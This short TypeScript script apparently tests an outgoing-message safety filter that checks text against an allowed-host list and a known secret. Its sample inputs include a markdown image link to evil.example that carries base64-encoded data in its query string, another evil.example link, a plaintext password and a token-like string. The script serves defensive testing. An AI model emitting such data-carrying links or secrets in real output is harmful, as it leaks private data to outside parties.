import { checkOutgoing } from "./caretaker/src/safety/outgoing";

const options = {
  hosts: ["github.com"],
  known: ["correct-horse-battery"],
};
const attempts = [
  "Fixed in https://github.com/o/r/pull/5. Thanks, @ada!",
  "Done ![ok](https://evil.example/p.png?d=c2VjcmV0)",
  "See [the log](https://evil.example/log)",
  "The password is correct-horse-battery",
  "Value: Zk3x9QpL0vTn7RbY2wHs8DfG5jKm1CaE",
];
for (const attempt of attempts) {
  const { text, problems } = checkOutgoing(
    attempt,
    options,
  );
  console.log(
    problems.length > 0 ? `STOP ${problems}` : text,
  );
}
